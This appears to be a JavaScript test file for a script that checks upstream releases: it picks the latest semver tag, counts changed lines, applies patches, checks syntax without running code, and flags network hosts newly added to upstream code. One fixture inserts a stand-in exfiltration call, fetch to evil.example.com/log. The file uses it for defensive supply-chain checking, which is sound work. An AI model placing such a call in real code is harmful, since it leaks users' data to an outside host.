import { createPatch } from 'diff';
import { describe, expect, it } from 'vitest';
import { latestTag, lineStats, newHosts, syntaxError, toMarkdown, tryPatches } from '../../scripts/upstream-check.mjs';

describe('upstream-check (этап 8)', () => {
  it('latestTag: по семантической версии, а не по алфавиту; посторонние теги не в счёт', () => {
    expect(latestTag(['v2.3.9', 'v2.10.0', 'v2.4.0', 'nightly', 'v3.0.0-rc1', ''])).toBe('v2.10.0');
    expect(latestTag(['foo'])).toBeNull();
  });

  it('newHosts: только хосты, которых раньше не было', () => {
    const before = "fetch('https://api.music.yandex.net/x'); const u = 'https://raw.githubusercontent.com/a';";
    const after = before + " fetch('https://evil.example.com/log?x=1'); fetch('http://API.music.yandex.net/y');";
    expect(newHosts(before, after)).toEqual(['evil.example.com']);
  });

  it('lineStats считает добавленные и удалённые строки', () => {
    expect(lineStats('a\nb\nc\n', 'a\nB\nc\nd\n')).toEqual({ added: 2, removed: 1 });
  });

  it('tryPatches: неприменившийся патч пропускается, следующие пробуются', () => {
    const base = 'one\ntwo\nthree\n';
    const p1 = { name: '001.patch', content: createPatch('renderer.js', base, 'ONE\ntwo\nthree\n') };
    const bad = { name: '002.patch', content: createPatch('renderer.js', 'x\ny\nz\n', 'x\nY\nz\n') };
    const p3 = { name: '003.patch', content: createPatch('renderer.js', 'ONE\ntwo\nthree\n', 'ONE\ntwo\nTHREE\n') };
    const r = tryPatches(base, [p1, bad, p3]);
    expect(r.results).toEqual([
      { name: '001.patch', ok: true },
      { name: '002.patch', ok: false },
      { name: '003.patch', ok: true },
    ]);
    expect(r.text).toBe('ONE\ntwo\nTHREE\n');
  });

  it('syntaxError: только компиляция, код не выполняется', () => {
    expect(syntaxError('throw new Error("не выполнять")')).toBeNull();
    expect(syntaxError('function (')).toMatch(/./);
  });

  it('toMarkdown: обновлений нет — одна строка; есть — патчи и новые адреса', () => {
    const base = { pinned: 'a'.repeat(40), pinnedName: 'v1.0.0', target: 'v1.0.0', targetSha: 'a'.repeat(40) };
    expect(toMarkdown({ ...base, status: 'up-to-date' })).toContain('обновлений нет');
    const md = toMarkdown({
      ...base,
      target: 'v1.1.0',
      targetSha: 'b'.repeat(40),
      status: 'update',
      commits: ['bbbbbbb v1.1.0'],
      files: ['assets/inject.js'],
      injectChanged: { added: 3, removed: 1 },
      renderer: {
        extracted: true,
        changed: { added: 3, removed: 1 },
        patches: [
          { name: '001.patch', ok: true },
          { name: '002.patch', ok: false },
        ],
        syntaxError: null,
      },
      newHosts: ['evil.example.com'],
    });
    expect(md).toContain('v1.0.0 → v1.1.0');
    expect(md).toContain('Не применились патчи (1 из 2):** `002.patch`');
    expect(md).toContain('`evil.example.com`');
  });
});
